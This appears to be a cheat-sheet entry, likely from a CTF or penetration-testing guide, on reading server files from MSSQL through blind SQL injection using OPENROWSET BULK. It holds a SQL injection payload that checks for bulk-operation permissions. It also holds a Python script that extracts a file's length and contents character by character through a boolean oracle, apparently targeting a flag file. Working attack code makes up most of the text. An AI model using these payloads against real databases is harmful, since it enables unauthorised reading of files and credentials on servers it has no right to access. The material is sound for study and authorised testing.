# File Read

## 1. Concept

With the right permissions, MSSQL can read arbitrary files via OPENROWSET with a BULK operation. SINGLE_CLOB stores the file as varchar (SINGLE_BLOB as varbinary, SINGLE_NCLOB as nvarchar).

```sql
-- Length of a file
SELECT LEN(BulkColumn) FROM OPENROWSET(BULK '<path>', SINGLE_CLOB) AS x

-- Contents of a file
SELECT BulkColumn FROM OPENROWSET(BULK '<path>', SINGLE_CLOB) AS x
```

---

## 2. Check Permissions

OPENROWSET is available to all, but BULK operations need ADMINISTER BULK OPERATIONS or ADMINISTER DATABASE BULK OPERATIONS.

```sql
maria' AND (SELECT COUNT(*) FROM fn_my_permissions(NULL,'DATABASE')
WHERE permission_name='ADMINISTER BULK OPERATIONS'
   OR permission_name='ADMINISTER DATABASE BULK OPERATIONS')>0;--
```

---

## 3. Reading a File Through the Oracle

Feed the OPENROWSET query into the blind oracle (boolean bisection shown).

```python
file_path = 'C:\\Windows\\System32\\flag.txt'

length = 1
while not oracle(f"(SELECT LEN(BulkColumn) FROM OPENROWSET(BULK '{file_path}', SINGLE_CLOB) AS x)={length}"):
    length += 1
print(f"[*] File length = {length}")

print("[*] File = ", end='')
for i in range(1, length + 1):
    low, high = 0, 127
    while low <= high:
        mid = (low + high) // 2
        if oracle(f"(SELECT ASCII(SUBSTRING(BulkColumn,{i},1)) FROM OPENROWSET(BULK '{file_path}', SINGLE_CLOB) AS x) BETWEEN {low} AND {mid}"):
            high = mid - 1
        else:
            low = mid + 1
    print(chr(low), end=''); sys.stdout.flush()
print()
```
